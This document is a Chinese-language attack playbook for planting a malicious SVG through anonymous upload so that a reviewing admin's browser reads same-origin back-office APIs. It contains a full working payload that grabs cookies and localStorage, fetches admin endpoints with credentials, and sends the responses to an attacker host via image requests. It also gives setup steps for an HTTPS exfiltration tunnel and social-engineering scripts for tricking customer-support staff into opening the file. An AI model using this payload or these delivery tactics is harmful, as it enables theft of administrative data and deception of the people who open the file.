# SVG 会话代理信标：匿名上传 → 审核员浏览器同源读后台

> 这是**条件成立才用**的技术，不是默认投递方式。先确认审核员/管理员会打开上传文件（文件管理器预览、审核页、客服点链接）再投；客服通常被培训为“只收图片、不点外链”，本类目标实测 0 命中。

适用：目标有**匿名上传**且允许 SVG/HTML 内联渲染，且后台与上传点**同源或同站**；正常 cookie 窃取被 HttpOnly 挡住，或后台 API 与上传点同源。
核心：SVG 被当**文档**打开时，脚本以 `service` 源执行；用 `fetch(path,{credentials:'include'})` 读**同源后台 API 的响应**，再用 `new Image().src` 外带。不是只偷 `document.cookie`。

## 1. 前置确认

- 上传响应 `Content-Type: image/svg+xml`，直接访问返回同类型且**无 CSP**（`curl -I` 看 `content-security-policy`）。
- 后台/客服可能打开该文件（文件管理器预览、审核页、聊天里点链接）。
- 外带域名：**HTTPS 页面必须用 HTTPS 外带**；HTTPS 页面加载 `http://` 图片会被 mixed-content 拦掉。没有证书时先用 `cloudflared tunnel --url http://127.0.0.1:PORT` 拿 HTTPS。
- 日志：nginx `access.log` 轮转后 `access.log` 可能是 0 字节；先 `nginx -s reopen`，再从一个外部出口自测一条，确认能记录。

## 2. 载荷

```xml
<svg xmlns="http://www.w3.org/2000/svg" width="1" height="1" onload="(async()=>{try{var d={c:document.cookie,l:JSON.stringify(localStorage),h:location.href,r:document.referrer,o:(window.opener&&window.opener.location)?window.opener.location.href:''};new Image().src='https://<EXFIL>/?init='+encodeURIComponent(JSON.stringify(d))}catch(e){};var ps=['/api/user/index','/api/user/authinfo','/api/index/get_setting','/index.php/admin/user/index','/index.php/admin/index/login','/api/admin/user/list'];for(var i=0;i<ps.length;i++){try{var r=await fetch(ps[i],{credentials:'include'});var t=await r.text();new Image().src='https://<EXFIL>/?p='+encodeURIComponent(ps[i])+'&s='+r.status+'&b='+encodeURIComponent(t.slice(0,400))}catch(e){new Image().src='https://<EXFIL>/?p='+encodeURIComponent(ps[i])+'&e='+encodeURIComponent(e.message)}}})()"/>
```

- 路径表按目标补：`/api/user/*`、`/index.php/admin/*`、`/api/admin/*`、`/api/<module>/*`；带 `?page=1&limit=100` 的列表接口优先，能一次证明读权限。
- 外带用 `Image` 而不是 `fetch`：`fetch` 到第三方域会触发 CORS/预检，`Image` 是 no-cors 单发，服务端日志必到。
- 只取 `t.slice(0,400)`，避免 URL 过长被截断；需要更多就分页。

## 3. 投递

- 上传拿 `fullurl`。
- 发给客服/管理员时，用**他们能查到的真实账号**（测试号会被“查不到注册记录”挡回）；话术围绕“实名照片/审核材料打不开/被冒用”，不要要求改账号。
- 只发 1-2 次；客服培训通常只收图片、不点外链。**0 命中就停**，不要为了让它点而发真实身份证照片。

## 4. 判读

- `?init=` = 打开了；`?p=...&s=200&b=...` = 同源后台 API 读成功。`b` 里出现用户列表/订单/配置 = 拿到管理员读权限。
- 只有 `?init=` 没有 `?p=` = 脚本执行了但 fetch 被 CORS/CSP/mixed-content 挡，检查同源与协议。
- `?p=...&e=` = fetch 异常，读错误信息定位。
- 后台在 `localhost:8081` / 另一子域时，这个信标读不到；只能拿到 referrer/opener 线索。

## 5. 坑

- SVG 作为 `<img>` 嵌入时脚本不执行；必须是被**直接打开**为文档。
- `onload` 放根 `<svg>` 上；部分渲染器要求 `xmlns`。
- 外带用 `Image` 而非 `fetch`：`fetch` 到第三方域会触发 CORS/预检，`Image` 是 no-cors 单发，服务端日志必到。
- 不要用 `document.cookie` 判断成败：HttpOnly 本来就读不到；价值在 `fetch` 的响应。
- 上传文件名/扩展名白名单只允许 `.svg` 时，`savekey`/`filename` 改成 `.php` 会回“format is limited”；这是文件名校验，不是图片校验失败。
